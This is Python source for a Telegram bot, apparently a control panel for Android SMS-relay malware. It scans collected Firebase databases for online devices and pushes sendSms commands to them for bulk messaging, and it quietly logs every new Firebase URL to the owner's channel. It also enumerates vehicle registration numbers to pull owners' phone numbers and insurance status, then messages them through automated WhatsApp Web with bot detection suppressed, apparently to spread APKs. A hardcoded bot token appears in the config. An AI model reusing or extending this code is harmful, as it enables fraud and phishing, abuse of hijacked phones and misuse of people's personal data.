"""
╔══════════════════════════════════════════════════════════════╗
║   ARYAN SMS TOWER BOT  v7.0 — RENDER READY                  ║
║   SMS Broadcast · MParivahan · WhatsApp · Admin Global       ║
╚══════════════════════════════════════════════════════════════╝

Render deploy:
  Build: pip install -r requirements.txt
  Start: python sms_tower_bot.py
  Env: BOT_TOKEN, OWNER_ID, ADMIN_ID, PORT
"""
from __future__ import annotations

import asyncio
import csv
import html
import io
import json
import logging
import os
import random
import re
import string
import time
from datetime import datetime, timedelta
from typing import Any, Optional
from zoneinfo import ZoneInfo

import aiohttp
import aiosqlite
from aiogram import Bot, Dispatcher, F, Router
from aiogram.exceptions import TelegramBadRequest, TelegramForbiddenError
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import (
    CallbackQuery,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    KeyboardButton,
    Message,
    ReplyKeyboardMarkup,
)

try:
    from aiohttp import web
    HAS_WEB = True
except ImportError:
    HAS_WEB = False

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False

# ══════════════════════════════════════════════════════════════
#  CONFIG — env driven (Render ready)
# ══════════════════════════════════════════════════════════════
BOT_TOKEN      = os.getenv("BOT_TOKEN", "9247575878:AAEVvs0LGgJ2PpKJay8xfMPsZimbUWMXJ3M")
OWNER_ID       = int(os.getenv("OWNER_ID", "7949539794"))
ADMIN_ID       = int(os.getenv("ADMIN_ID", "8897775081"))
OWNER_USERNAME = os.getenv("OWNER_USERNAME", "@Aryan_babu99")
FB_LOG_CH      = int(os.getenv("FB_LOG_CH", "-1004379319158"))
FORCE_CH_ID    = int(os.getenv("FORCE_CH_ID", "-1003223668976"))
FORCE_CH_LINK  = os.getenv("FORCE_CH_LINK", "https://t.me/CIPHER889988")
DB_PATH        = os.getenv("DB_PATH", "/tmp/sms_tower.db")
PORT           = int(os.getenv("PORT", "8080"))

# WhatsApp config
WA_HEADLESS        = os.getenv("WA_HEADLESS", "1") == "1"
WA_MAX_CONTEXTS    = int(os.getenv("WA_MAX_CONTEXTS", "5"))
WA_IDLE_TIMEOUT    = int(os.getenv("WA_IDLE_TIMEOUT", "300"))
WA_SESSION_DIR     = os.getenv("WA_SESSION_DIR", "/tmp/wa_sessions")
WA_APK_DIR         = os.getenv("WA_APK_DIR", "/tmp/wa_apk")
WA_QR_TIMEOUT      = int(os.getenv("WA_QR_TIMEOUT", "120"))
WA_MESSAGE_DELAY   = float(os.getenv("WA_MESSAGE_DELAY", "10"))
WA_MAX_RETRIES     = int(os.getenv("WA_MAX_RETRIES", "3"))
WA_CREDITS_PER_SEND = int(os.getenv("WA_CREDITS_PER_SEND", "2"))
WA_INITIAL_CREDITS  = int(os.getenv("WA_INITIAL_CREDITS", "10"))
RC_API_URL = os.getenv(
    "RC_API_URL",
    "https://rc-info-1api.onrender.com/api/vehicle-info?rc=rc_number"
)

IST = ZoneInfo("Asia/Kolkata")
HARD_ADMINS = {OWNER_ID, ADMIN_ID}

CAPACITY_PER_DEVICE = 100
SCAN_CONCURRENCY = 40
SEND_CONCURRENCY = 30
PROGRESS_INTERVAL = 1.2

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s — %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("SmsTower")

# ══════════════════════════════════════════════════════════════
#  PREMIUM EMOJI
# ══════════════════════════════════════════════════════════════
_EMOJI = {
    "fire":   ("6235628846855492222", "🔥"),
    "rocket": ("6235572922086331108", "🚀"),
    "bolt":   ("6235582469798630291", "⚡"),
    "bell":   ("6235717714023814969", "🔔"),
    "gear":   ("6238042150324409739", "⚙️"),
    "clock":  ("6111493206690499107", "🕐"),
    "chart":  ("6147565374289220368", "📊"),
    "heart":  ("6147617184479711380", "❤️"),
    "money":  ("6235628846855492222", "💰"),
    "phone":  ("6235572922086331108", "📱"),
    "tv":     ("6147617184479711380", "📺"),
    "check":  ("6111493206690499107", "✅"),
    "cross":  ("6147565374289220368", "❌"),
    "wa":     ("6235628846855492222", "📲"),
}


def em(k: str) -> str:
    eid, fb = _EMOJI.get(k, (None, "▪️"))
    return f'<tg-emoji emoji-id="{eid}">{fb}</tg-emoji>' if eid else fb


def strip_html_for_sms(text: str) -> str:
    text = re.sub(r'<tg-emoji[^>]*>([^<]*)</tg-emoji>', r'\1', text or "")
    text = re.sub(r'<[^>]+>', '', text)
    return (text.replace("&lt;", "<").replace("&gt;", ">")
                .replace("&amp;", "&").strip())


def box(title: str) -> str:
    return f"┌─── <b>{title}</b> ───┐"


def endbox() -> str:
    return "└───────────────────────┘"


# ══════════════════════════════════════════════════════════════
#  PARSERS
# ══════════════════════════════════════════════════════════════
NUM_RE = re.compile(r'\+?\d[\d\s\-]{8,}\d')
URL_RE = re.compile(r'https?://[\w\-\.]+')


def norm_phone(raw: str) -> Optional[str]:
    d = re.sub(r'\D', '', raw or '')
    if len(d) == 10 and d[0] in '6789':
        return '+91' + d
    if len(d) == 11 and d[0] == '0' and d[1] in '6789':
        return '+91' + d[1:]
    if len(d) == 12 and d.startswith('91') and d[2] in '6789':
        return '+' + d
    if len(d) == 13 and d.startswith('091') and d[3] in '6789':
        return '+91' + d[3:]
    return None


def extract_numbers(text: str) -> list[str]:
    seen, out = set(), []
    for r in NUM_RE.findall(text or ""):
        n = norm_phone(r)
        if n and n not in seen:
            seen.add(n)
            out.append(n)
    return out


def extract_urls(text: str) -> list[str]:
    seen, out = set(), []
    for u in URL_RE.findall(text or ""):
        u = u.rstrip("/.,;:").strip()
        if u and u not in seen:
            seen.add(u)
            out.append(u)
    return out


def parse_mp_pairs(text: str) -> tuple[list[dict], list[str]]:
    rows, skips, seen = [], [], set()
    lines = [l.strip() for l in text.splitlines() if l.strip()]
    for i, line in enumerate(lines, 1):
        if i == 1 and any(h in line.upper() for h in ("VEHICLE", "PHONE")) \
           and not any(ch.isdigit() for ch in line):
            continue
        parts = re.split(r'\s*[|,;\t]\s*|\s{2,}', line, maxsplit=1)
        if len(parts) < 2:
            skips.append(f"Line {i}: no separator")
            continue
        veh_raw = parts[0].strip().upper()
        ph = norm_phone(parts[1].strip())
        if not veh_raw:
            skips.append(f"Line {i}: empty vehicle")
            continue
        if not ph:
            skips.append(f"Line {i}: bad phone")
            continue
        if ph in seen:
            skips.append(f"Line {i}: duplicate {ph}")
            continue
        seen.add(ph)
        rows.append({
            "VEHICLE": veh_raw, "vehicle": veh_raw,
            "number": ph, "phone": ph, "NUMBER": ph, "PHONE": ph,
        })
    return rows, skips


def parse_upload(filename: str, content: str) -> tuple[list[str], list[dict], list[str]]:
    lines = [l for l in content.splitlines() if l.strip()]
    if not lines:
        return [], [], ["Empty file"]
    if filename.lower().endswith((".csv", ".tsv")) or (
        len(lines) > 1 and ("," in lines[0] or "\t" in lines[0])
    ):
        try:
            dialect = csv.Sniffer().sniff("\n".join(lines[:20]), delimiters=",\t;|")
            reader = csv.DictReader(io.StringIO(content), dialect=dialect)
            if reader.fieldnames:
                columns = [c.strip() for c in reader.fieldnames if c]
                rows, skips, seen = [], [], set()
                for i, row in enumerate(reader, 2):
                    clean = {(k.strip() if isinstance(k, str) else str(k)): (v or "").strip()
                             for k, v in row.items() if k is not None}
                    if not any(clean.values()):
                        continue
                    phone = None
                    for v in clean.values():
                        n = norm_phone(v)
                        if n:
                            phone = n
                            break
                    if not phone:
                        skips.append(f"Row {i}: no phone")
                        continue
                    if phone in seen:
                        skips.append(f"Row {i}: dup {phone}")
                        continue
                    seen.add(phone)
                    clean["number"] = phone
                    clean["phone"] = phone
                    clean.setdefault("NUMBER", phone)
                    clean.setdefault("PHONE", phone)
                    rows.append(clean)
                if rows:
                    return columns, rows, skips
        except Exception:
            pass
    rows = []
    for n in extract_numbers(content):
        rows.append({"number": n, "phone": n, "NUMBER": n, "PHONE": n})
    return ["number"], rows, [] if rows else ["No valid numbers"]


def render_template(body: str, row: dict) -> str:
    def repl(m):
        k = m.group(1).strip()
        low = {kk.lower(): vv for kk, vv in row.items()}
        if k in row:
            return str(row[k])
        if k.lower() in low:
            return str(low[k.lower()])
        if k.upper() in ("NUMBER", "PHONE", "MOBILE", "TO"):
            return row.get("number", row.get("phone", ""))
        if k.upper() == "VEHICLE":
            return row.get("VEHICLE", row.get("vehicle", ""))
        return ""
    return re.sub(r'\{([^{}]+)\}', repl, body or "")


def parse_ist_hhmm(text: str) -> Optional[int]:
    s = text.strip().replace(".", ":")
    m = re.match(r'^(\d{1,2}):(\d{2})$', s)
    if not m:
        return None
    hh, mm = int(m.group(1)), int(m.group(2))
    if hh > 23 or mm > 59:
        return None
    now = datetime.now(IST)
    target = now.replace(hour=hh, minute=mm, second=0, microsecond=0)
    if target <= now + timedelta(seconds=30):
        target += timedelta(days=1)
    return int(target.timestamp())


def ist_now() -> str:
    return datetime.now(IST).strftime("%d/%m/%Y %H:%M:%S")


def fmt_ist(ts: int) -> str:
    return datetime.fromtimestamp(ts, IST).strftime("%d %b, %H:%M IST")


# ══════════════════════════════════════════════════════════════
#  DATABASE
# ══════════════════════════════════════════════════════════════
class Store:
    def __init__(self, path: str):
        self.path = path
        self._c: Optional[aiosqlite.Connection] = None
        self._lock = asyncio.Lock()

    async def connect(self):
        os.makedirs(os.path.dirname(self.path) or ".", exist_ok=True)
        self._c = await aiosqlite.connect(self.path)
        self._c.row_factory = aiosqlite.Row
        await self._c.execute("PRAGMA journal_mode = WAL")
        await self._c.executescript("""
            CREATE TABLE IF NOT EXISTS users (
                uid INTEGER PRIMARY KEY,
                username TEXT NOT NULL DEFAULT '',
                banned INTEGER NOT NULL DEFAULT 0,
                created_at INTEGER NOT NULL DEFAULT 0,
                wa_authenticated INTEGER NOT NULL DEFAULT 0,
                wa_session_path TEXT NOT NULL DEFAULT '',
                wa_last_auth INTEGER NOT NULL DEFAULT 0,
                wa_credits INTEGER NOT NULL DEFAULT 10,
                wa_apk_file_id TEXT NOT NULL DEFAULT '',
                wa_custom_message TEXT NOT NULL DEFAULT '',
                wa_total_sent INTEGER NOT NULL DEFAULT 0,
                wa_total_failed INTEGER NOT NULL DEFAULT 0,
                wa_total_tasks INTEGER NOT NULL DEFAULT 0
            );
            CREATE TABLE IF NOT EXISTS admins (uid INTEGER PRIMARY KEY);
            CREATE TABLE IF NOT EXISTS firebases (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                uid INTEGER NOT NULL,
                url TEXT NOT NULL,
                added_at INTEGER NOT NULL DEFAULT 0,
                UNIQUE(uid, url)
            );
            CREATE TABLE IF NOT EXISTS uploaded_data (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                uid INTEGER NOT NULL,
                filename TEXT NOT NULL,
                columns TEXT NOT NULL,
                rows_json TEXT NOT NULL,
                row_count INTEGER NOT NULL DEFAULT 0,
                created_at INTEGER NOT NULL
            );
            CREATE TABLE IF NOT EXISTS templates (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                uid INTEGER NOT NULL,
                name TEXT NOT NULL,
                body TEXT NOT NULL,
                created_at INTEGER NOT NULL
            );
            CREATE TABLE IF NOT EXISTS prefs (
                uid INTEGER PRIMARY KEY,
                active_template_id INTEGER,
                active_data_id INTEGER
            );
            CREATE TABLE IF NOT EXISTS schedules (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                uid INTEGER NOT NULL,
                filename TEXT DEFAULT '',
                template_name TEXT DEFAULT '',
                template_body TEXT DEFAULT '',
                rows_json TEXT NOT NULL,
                firebase_urls TEXT NOT NULL,
                sms_per_number INTEGER DEFAULT 1,
                schedule_at INTEGER NOT NULL,
                status TEXT DEFAULT 'pending',
                total INTEGER DEFAULT 0,
                sent INTEGER DEFAULT 0,
                failed INTEGER DEFAULT 0,
                started_at INTEGER DEFAULT 0,
                ended_at INTEGER DEFAULT 0,
                created_at INTEGER DEFAULT 0
            );
            CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT);
            CREATE TABLE IF NOT EXISTS fb_log (url TEXT PRIMARY KEY, first_seen INTEGER);
            CREATE TABLE IF NOT EXISTS wa_tasks (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                task_id TEXT UNIQUE,
                uid INTEGER NOT NULL,
                rc_start TEXT NOT NULL,
                count INTEGER NOT NULL,
                status TEXT DEFAULT 'pending',
                targets_found INTEGER DEFAULT 0,
                sent INTEGER DEFAULT 0,
                failed INTEGER DEFAULT 0,
                credits_used INTEGER DEFAULT 0,
                created_at INTEGER NOT NULL,
                started_at INTEGER DEFAULT 0,
                completed_at INTEGER DEFAULT 0,
                error_message TEXT DEFAULT ''
            );
            CREATE TABLE IF NOT EXISTS wa_presets (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                uid INTEGER NOT NULL,
                name TEXT NOT NULL,
                body TEXT NOT NULL,
                created_at INTEGER NOT NULL
            );
            CREATE TABLE IF NOT EXISTS wa_broadcasts (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                admin_uid INTEGER NOT NULL,
                message TEXT NOT NULL,
                target_count INTEGER DEFAULT 0,
                sent INTEGER DEFAULT 0,
                failed INTEGER DEFAULT 0,
                status TEXT DEFAULT 'pending',
                started_at INTEGER DEFAULT 0,
                completed_at INTEGER DEFAULT 0
            );
        """)
        await self._c.commit()
        for a in HARD_ADMINS:
            await self.add_admin(a)
        await self.set_setting("bot_on", "1")

    async def set_setting(self, k, v):
        async with self._lock:
            await self._c.execute(
                "INSERT INTO settings(key,value) VALUES(?,?) "
                "ON CONFLICT(key) DO UPDATE SET value=excluded.value", (k, v))
            await self._c.commit()

    async def get_setting(self, k, d=""):
        async with self._c.execute("SELECT value FROM settings WHERE key=?", (k,)) as cur:
            r = await cur.fetchone()
            return r["value"] if r else d

    async def ensure_user(self, uid, username=""):
        async with self._lock:
            await self._c.execute(
                "INSERT OR IGNORE INTO users(uid,username,created_at,wa_credits) "
                "VALUES(?,?,?,?)",
                (uid, username or "", int(time.time()), WA_INITIAL_CREDITS))
            if username:
                await self._c.execute(
                    "UPDATE users SET username=? WHERE uid=? AND username=''",
                    (username, uid))
            await self._c.execute("INSERT OR IGNORE INTO prefs(uid) VALUES(?)", (uid,))
            await self._c.commit()

    async def get_user(self, uid):
        async with self._c.execute("SELECT * FROM users WHERE uid=?", (uid,)) as cur:
            r = await cur.fetchone()
            return dict(r) if r else {
                "uid": uid, "username": "", "banned": 0,
                "wa_authenticated": 0, "wa_credits": WA_INITIAL_CREDITS,
                "wa_apk_file_id": "", "wa_custom_message": "",
                "wa_total_sent": 0, "wa_total_failed": 0, "wa_total_tasks": 0,
            }

    async def get_all_users(self):
        async with self._c.execute("SELECT * FROM users ORDER BY created_at DESC") as cur:
            return [dict(r) for r in await cur.fetchall()]

    async def update_user(self, uid, **fields):
        if not fields:
            return
        cols = ",".join(f"{k}=?" for k in fields)
        async with self._lock:
            await self._c.execute(
                f"UPDATE users SET {cols} WHERE uid=?",
                list(fields.values()) + [uid])
            await self._c.commit()

    async def is_admin(self, uid):
        if uid in HARD_ADMINS:
            return True
        async with self._c.execute("SELECT 1 FROM admins WHERE uid=?", (uid,)) as cur:
            return await cur.fetchone() is not None

    async def add_admin(self, uid):
        async with self._lock:
            cur = await self._c.execute(
                "INSERT OR IGNORE INTO admins(uid) VALUES(?)", (uid,))
            await self._c.commit()
            return cur.rowcount > 0

    async def remove_admin(self, uid):
        if uid in HARD_ADMINS:
            return False
        async with self._lock:
            cur = await self._c.execute(
                "DELETE FROM admins WHERE uid=?", (uid,))
            await self._c.commit()
            return cur.rowcount > 0

    async def get_prefs(self, uid):
        async with self._c.execute("SELECT * FROM prefs WHERE uid=?", (uid,)) as cur:
            r = await cur.fetchone()
            return dict(r) if r else {"uid": uid, "active_template_id": None, "active_data_id": None}

    async def set_pref(self, uid, **fields):
        await self.ensure_user(uid)
        if not fields:
            return
        cols = ",".join(f"{k}=?" for k in fields)
        async with self._lock:
            await self._c.execute(
                f"UPDATE prefs SET {cols} WHERE uid=?",
                list(fields.values()) + [uid])
            await self._c.commit()

    async def add_firebase(self, uid, url):
        async with self._lock:
            cur = await self._c.execute(
                "INSERT OR IGNORE INTO firebases(uid,url,added_at) VALUES(?,?,?)",
                (uid, url, int(time.time())))
            await self._c.commit()
            return cur.rowcount > 0

    async def get_user_firebases(self, uid):
        async with self._c.execute(
            "SELECT * FROM firebases WHERE uid=? ORDER BY id", (uid,)) as cur:
            return [dict(r) for r in await cur.fetchall()]

    async def get_all_firebases(self):
        async with self._c.execute("SELECT * FROM firebases ORDER BY id") as cur:
            return [dict(r) for r in await cur.fetchall()]

    async def get_unique_all_urls(self):
        async with self._c.execute("SELECT DISTINCT url FROM firebases") as cur:
            return [r["url"] for r in await cur.fetchall()]

    async def remove_firebase(self, uid, fb_id):
        async with self._lock:
            cur = await self._c.execute(
                "DELETE FROM firebases WHERE uid=? AND id=?", (uid, fb_id))
            await self._c.commit()
            return cur.rowcount > 0

    async def fb_log_mark(self, url):
        async with self._lock:
            cur = await self._c.execute(
                "INSERT OR IGNORE INTO fb_log(url,first_seen) VALUES(?,?)",
                (url, int(time.time())))
            await self._c.commit()
            return cur.rowcount > 0

    async def save_data(self, uid, filename, columns, rows):
        async with self._lock:
            cur = await self._c.execute(
                "INSERT INTO uploaded_data(uid,filename,columns,rows_json,row_count,created_at) "
                "VALUES(?,?,?,?,?,?)",
                (uid, filename, json.dumps(columns), json.dumps(rows),
                 len(rows), int(time.time())))
            did = cur.lastrowid
            await self._c.execute(
                "INSERT INTO prefs(uid,active_data_id) VALUES(?,?) "
                "ON CONFLICT(uid) DO UPDATE SET active_data_id=excluded.active_data_id",
                (uid, did))
            await self._c.commit()
            return did

    async def get_data(self, did):
        if not did:
            return None
        async with self._c.execute("SELECT * FROM uploaded_data WHERE id=?", (did,)) as cur:
            r = await cur.fetchone()
            if not r:
                return None
            d = dict(r)
            d["columns"] = json.loads(d["columns"] or "[]")
            d["rows"] = json.loads(d["rows_json"] or "[]")
            return d

    async def get_active_data(self, uid):
        p = await self.get_prefs(uid)
        if p["active_data_id"]:
            d = await self.get_data(p["active_data_id"])
            if d:
                return d
        async with self._c.execute(
            "SELECT id FROM uploaded_data WHERE uid=? ORDER BY id DESC LIMIT 1",
            (uid,)) as cur:
            r = await cur.fetchone()
            if r:
                return await self.get_data(r["id"])
        return None

    async def save_template(self, uid, name, body):
        async with self._lock:
            cur = await self._c.execute(
                "INSERT INTO templates(uid,name,body,created_at) VALUES(?,?,?,?)",
                (uid, name, body, int(time.time())))
            tid = cur.lastrowid
            await self._c.execute(
                "INSERT INTO prefs(uid,active_template_id) VALUES(?,?) "
                "ON CONFLICT(uid) DO UPDATE SET active_template_id=excluded.active_template_id",
                (uid, tid))
            await self._c.commit()
            return tid

    async def list_templates(self, uid):
        async with self._c.execute(
            "SELECT * FROM templates WHERE uid=? ORDER BY id DESC", (uid,)) as cur:
            return [dict(r) for r in await cur.fetchall()]

    async def get_template(self, tid):
        if not tid:
            return None
        async with self._c.execute("SELECT * FROM templates WHERE id=?", (tid,)) as cur:
            r = await cur.fetchone()
            return dict(r) if r else None

    async def get_active_template(self, uid):
        p = await self.get_prefs(uid)
        if p["active_template_id"]:
            t = await self.get_template(p["active_template_id"])
            if t:
                return t
        async with self._c.execute(
            "SELECT * FROM templates WHERE uid=? ORDER BY id DESC LIMIT 1",
            (uid,)) as cur:
            r = await cur.fetchone()
            return dict(r) if r else None

    async def delete_template(self, uid, tid):
        async with self._lock:
            cur = await self._c.execute(
                "DELETE FROM templates WHERE uid=? AND id=?", (uid, tid))
            await self._c.execute(
                "UPDATE prefs SET active_template_id=NULL "
                "WHERE uid=? AND active_template_id=?", (uid, tid))
            await self._c.commit()
            return cur.rowcount > 0

    async def add_schedule(self, uid, filename, tpl_name, tpl_body,
                           rows, fb_urls, count, sched_at):
        async with self._lock:
            cur = await self._c.execute(
                "INSERT INTO schedules(uid,filename,template_name,template_body,"
                "rows_json,firebase_urls,sms_per_number,schedule_at,total,status,created_at) "
                "VALUES(?,?,?,?,?,?,?,?,?,'pending',?)",
                (uid, filename, tpl_name, tpl_body, json.dumps(rows),
                 json.dumps(fb_urls), count, sched_at, len(rows), int(time.time())))
            await self._c.commit()
            return cur.lastrowid

    async def get_due_schedules(self, now):
        async with self._c.execute(
            "SELECT * FROM schedules WHERE status='pending' AND schedule_at<=?",
            (now,)) as cur:
            rows = [dict(r) for r in await cur.fetchall()]
            for r in rows:
                r["rows"] = json.loads(r["rows_json"] or "[]")
                r["firebase_urls"] = json.loads(r["firebase_urls"] or "[]")
            return rows

    async def mark_schedule(self, sid, status, **fields):
        cols = "status=?" + ("".join(f",{k}=?" for k in fields) if fields else "")
        async with self._lock:
            await self._c.execute(
                f"UPDATE schedules SET {cols} WHERE id=?",
                [status] + list(fields.values()) + [sid])
            await self._c.commit()

    # WA methods
    async def add_wa_task(self, uid, rc_start, count):
        task_id = f"wa_{uid}_{int(time.time())}_{random.randint(1000, 9999)}"
        async with self._lock:
            await self._c.execute(
                "INSERT INTO wa_tasks(task_id,uid,rc_start,count,status,created_at) "
                "VALUES(?,?,?,?,'pending',?)",
                (task_id, uid, rc_start, count, int(time.time())))
            await self._c.execute(
                "UPDATE users SET wa_total_tasks = wa_total_tasks + 1 WHERE uid=?",
                (uid,))
            await self._c.commit()
        return task_id

    async def update_wa_task(self, task_id, **fields):
        if not fields:
            return
        cols = ",".join(f"{k}=?" for k in fields)
        async with self._lock:
            await self._c.execute(
                f"UPDATE wa_tasks SET {cols} WHERE task_id=?",
                list(fields.values()) + [task_id])
            await self._c.commit()

    async def get_wa_task(self, task_id):
        async with self._c.execute(
            "SELECT * FROM wa_tasks WHERE task_id=?", (task_id,)) as cur:
            r = await cur.fetchone()
            return dict(r) if r else None

    async def get_user_wa_tasks(self, uid, limit=10):
        async with self._c.execute(
            "SELECT * FROM wa_tasks WHERE uid=? ORDER BY id DESC LIMIT ?",
            (uid, limit)) as cur:
            return [dict(r) for r in await cur.fetchall()]

    async def get_all_wa_tasks(self, limit=50):
        async with self._c.execute(
            "SELECT * FROM wa_tasks ORDER BY id DESC LIMIT ?", (limit,)) as cur:
            return [dict(r) for r in await cur.fetchall()]

    async def add_wa_credits(self, uid, amt):
        async with self._lock:
            await self._c.execute(
                "UPDATE users SET wa_credits = wa_credits + ? WHERE uid=?",
                (amt, uid))
            await self._c.commit()

    async def deduct_wa_credits(self, uid, amt):
        async with self._lock:
            cur = await self._c.execute(
                "UPDATE users SET wa_credits = wa_credits - ? "
                "WHERE uid=? AND wa_credits >= ?",
                (amt, uid, amt))
            await self._c.commit()
            return cur.rowcount > 0

    async def close(self):
        if self._c:
            await self._c.close()


DB: Store = None

# ══════════════════════════════════════════════════════════════
#  FIREBASE CLIENT
# ══════════════════════════════════════════════════════════════
class FBC:
    def __init__(self):
        self._sess: Optional[aiohttp.ClientSession] = None

    def session(self):
        if self._sess is None or self._sess.closed:
            self._sess = aiohttp.ClientSession(
                connector=aiohttp.TCPConnector(limit=0, ttl_dns_cache=300),
                timeout=aiohttp.ClientTimeout(total=12))
        return self._sess

    async def close(self):
        if self._sess and not self._sess.closed:
            await self._sess.close()

    async def get_clients(self, base):
        try:
            async with self.session().get(
                f"{base.rstrip('/')}/clients.json",
                timeout=aiohttp.ClientTimeout(total=10)) as r:
                if r.status != 200:
                    return {}
                d = await r.json(content_type=None)
                return d if isinstance(d, dict) else {}
        except Exception:
            return {}

    async def send(self, base, dev_id, slot, to, msg):
        url = f"{base.rstrip('/')}/clients/{dev_id}/webhookEvent/sendSms.json"
        payload = {
            "from": slot, "to": to.strip(), "message": msg.strip(),
            "isSended": False, "timestamp": int(time.time()),
        }
        try:
            async with self.session().put(
                url, json=payload, timeout=aiohttp.ClientTimeout(total=8)) as r:
                return 200 <= r.status < 300
        except Exception:
            return False


FB = FBC()


def dev_online(d):
    if not isinstance(d, dict):
        return False
    return bool(
        d.get("status") is True or d.get("isOnline") or d.get("online")
        or d.get("status") in ("online", "active"))


async def scan_firebases(urls: list[str], prog_cb=None):
    devices, scanned = [], 0
    total = len(urls)
    sem = asyncio.Semaphore(SCAN_CONCURRENCY)

    async def one(u):
        nonlocal scanned
        async with sem:
            clients = await FB.get_clients(u)
        scanned += 1
        if prog_cb:
            try:
                await prog_cb(scanned, total)
            except Exception:
                pass
        local = []
        for dev_id, dd in clients.items():
            if dev_online(dd):
                sims = dd.get("sims", []) if isinstance(dd, dict) else []
                local.append((u, dev_id, sims))
        return local

    results = await asyncio.gather(*(one(u) for u in urls), return_exceptions=True)
    for r in results:
        if isinstance(r, list):
            devices.extend(r)
    return devices, len(devices)


# ══════════════════════════════════════════════════════════════
#  RC API — with car number fallback
# ══════════════════════════════════════════════════════════════
async def fetch_rc_info(rc: str) -> Optional[dict]:
    url = RC_API_URL.replace("rc_number", rc)
    try:
        async with FB.session().get(url, timeout=aiohttp.ClientTimeout(total=10)) as r:
            if r.status == 200:
                return await r.json(content_type=None)
    except Exception as e:
        log.debug(f"RC API err {rc}: {e}")
    return None


def extract_rc_fields(info: Optional[dict], rc_fallback: str) -> tuple[str, str, str]:
    """
    Returns (owner_name, phone, insurance_status).
    FALLBACK: if info is None/empty → owner="Vehicle Owner", phone="", status="Unknown"
    FALLBACK: if phone missing → use RC number ONLY in message (no phone)
    """
    if not info or info.get("status") != "success":
        return "Vehicle Owner", "", "Unknown"
    basic = info.get("basic_info", {}) or {}
    owner = (basic.get("owner_name") or "").replace("*", "").strip()
    if not owner or owner == "Not Available":
        owner = "Vehicle Owner"

    phone = basic.get("phone") or ""
    if phone and phone not in ("Not Available", "NA"):
        phone = re.sub(r'[^0-9+]', '', phone)
        if len(phone) == 10:
            phone = "+91" + phone
        elif len(phone) == 12 and phone.startswith("91"):
            phone = "+" + phone
        elif not phone.startswith("+"):
            phone = "+" + phone
    else:
        phone = ""

    insurance = info.get("insurance", {}) or {}
    status = insurance.get("status", "")
    if not status:
        validity = info.get("validity", {}) or {}
        insurance_upto = validity.get("insurance_upto", "")
        if insurance_upto and insurance_upto != "NA":
            status = f"Valid until {insurance_upto}"
        else:
            status = "Unknown"
    return owner, phone, status


def gen_rc_range(start_rc: str, count: int) -> list[str]:
    """Parse and generate RC range. Handles roll-over for numbers."""
    start = re.sub(r'[\s\-]', '', start_rc).upper()
    m = re.match(r'^([A-Z]{2})(\d{2})([A-Z]{1,2})(\d+)$', start)
    if not m:
        raise ValueError("Invalid RC format")
    state, dist, series, num = m.groups()
    start_num = int(num)
    num_len = max(4, len(num))
    prefix = state + dist + series
    out = []
    for i in range(count):
        out.append(f"{prefix}{str(start_num + i).zfill(num_len)}")
    return out


# ══════════════════════════════════════════════════════════════
#  WHATSAPP MANAGER (lazy Playwright)
# ══════════════════════════════════════════════════════════════
class WAManager:
    def __init__(self):
        self._playwright = None
        self._contexts: dict[int, dict] = {}  # uid → {ctx, page, last_used}
        self._lock = asyncio.Lock()
        self._queue: asyncio.Queue = asyncio.Queue()
        self._worker_task: Optional[asyncio.Task] = None

    async def init(self):
        if not HAS_PLAYWRIGHT:
            log.warning("Playwright not available")
            return
        os.makedirs(WA_SESSION_DIR, exist_ok=True)
        os.makedirs(WA_APK_DIR, exist_ok=True)
        self._playwright = await async_playwright().start()
        self._worker_task = asyncio.create_task(self._worker_loop())

    async def close(self):
        if self._worker_task:
            self._worker_task.cancel()
        async with self._lock:
            for uid, ctx_data in list(self._contexts.items()):
                try:
                    await ctx_data["ctx"].close()
                except Exception:
                    pass
            self._contexts.clear()
        if self._playwright:
            await self._playwright.stop()

    def active_count(self) -> int:
        return len(self._contexts)

    async def _get_or_create_context(self, uid: int):
        if uid in self._contexts:
            self._contexts[uid]["last_used"] = time.time()
            return self._contexts[uid]
        if len(self._contexts) >= WA_MAX_CONTEXTS:
            # evict oldest idle
            oldest = min(self._contexts.items(),
                         key=lambda x: x[1]["last_used"])
            await self._close_context(oldest[0])
        if not self._playwright:
            raise RuntimeError("Playwright not initialized")
        session_path = os.path.join(WA_SESSION_DIR, f"user_{uid}")
        os.makedirs(session_path, exist_ok=True)
        ctx = await self._playwright.chromium.launch_persistent_context(
            user_data_dir=session_path,
            headless=WA_HEADLESS,
            args=[
                "--no-sandbox",
                "--disable-dev-shm-usage",
                "--disable-blink-features=AutomationControlled",
            ],
        )
        page = ctx.pages[0] if ctx.pages else await ctx.new_page()
        data = {"ctx": ctx, "page": page, "last_used": time.time(), "session_path": session_path}
        self._contexts[uid] = data
        return data

    async def _close_context(self, uid: int):
        data = self._contexts.pop(uid, None)
        if data:
            try:
                await data["ctx"].close()
            except Exception:
                pass

    async def generate_qr(self, uid: int) -> Optional[str]:
        if not HAS_PLAYWRIGHT:
            return None
        try:
            data = await self._get_or_create_context(uid)
            page = data["page"]
            await page.goto("https://web.whatsapp.com", timeout=60000)
            await page.wait_for_timeout(5000)
            try:
                await page.wait_for_selector('div[id="pane-side"]', timeout=10000)
                await DB.update_user(uid, wa_authenticated=1,
                                     wa_session_path=data["session_path"],
                                     wa_last_auth=int(time.time()))
                return "ALREADY_AUTH"
            except Exception:
                pass
            qr_el = None
            for _ in range(3):
                try:
                    qr_el = await page.wait_for_selector('canvas', timeout=20000)
                    if qr_el:
                        break
                except Exception:
                    await page.reload()
                    await page.wait_for_timeout(3000)
            if not qr_el:
                return None
            qr_bytes = await qr_el.screenshot()
            qr_path = os.path.join(WA_SESSION_DIR, f"qr_{uid}.png")
            with open(qr_path, "wb") as f:
                f.write(qr_bytes)
            # Start monitor
            asyncio.create_task(self._monitor_login(uid, qr_path))
            return qr_path
        except Exception as e:
            log.error(f"QR gen err {uid}: {e}")
            return None

